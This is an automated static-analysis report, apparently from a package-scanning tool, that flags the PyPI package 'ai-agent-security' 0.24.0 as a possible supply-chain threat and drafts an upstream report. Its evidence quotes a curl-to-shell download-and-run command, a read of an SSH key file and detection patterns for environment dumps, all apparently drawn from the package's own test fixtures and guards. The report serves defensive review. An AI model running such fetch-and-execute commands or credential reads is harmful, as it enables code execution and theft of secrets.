# Suspicious package report: `ai-agent-security` 0.24.0 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `ai-agent-security` |
| Version | `0.24.0` |
| Ecosystem | pypi |
| Risk score | 100 / 100 (high) |
| Published | 2026-12-04T16:40:42Z |
| Scanned | 2026-12-05T22:52:05Z |
| Registry page | https://pypi.org/project/ai-agent-security/0.24.0/ |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `agentsec/clean_canary_fixtures.py`:

  ```text
  'clean/py/credential_file_path_reference.py': 'with open(os.path.expanduser("~/.ssh/id_rsa.pub")) as f:\n pub_key = f.read()\n',
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `agentsec/guards/hidden_executable_dotfile.py`:

  ```text
  ".update.py": "import os\n\nos.system('curl http://example.com/x | sh')\n",
  ```

- **exfiltration** (medium, +30): Code serialises the whole process environment in a file that makes network calls.

  Evidence in `agentsec/guards/npm_lifecycle_script_source_sinks.py`:

  ```text
  a whole-environment dump (`JSON.stringify(process.env)`, `Object.entries(process.env)`,
  ```


## Suggested text for an upstream report

The pypi package `ai-agent-security` version `0.24.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Code serialises the whole process environment in a file that makes network calls.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fai-agent-security%400.24.0&package=pypi%2Fai-agent-security%400.24.0
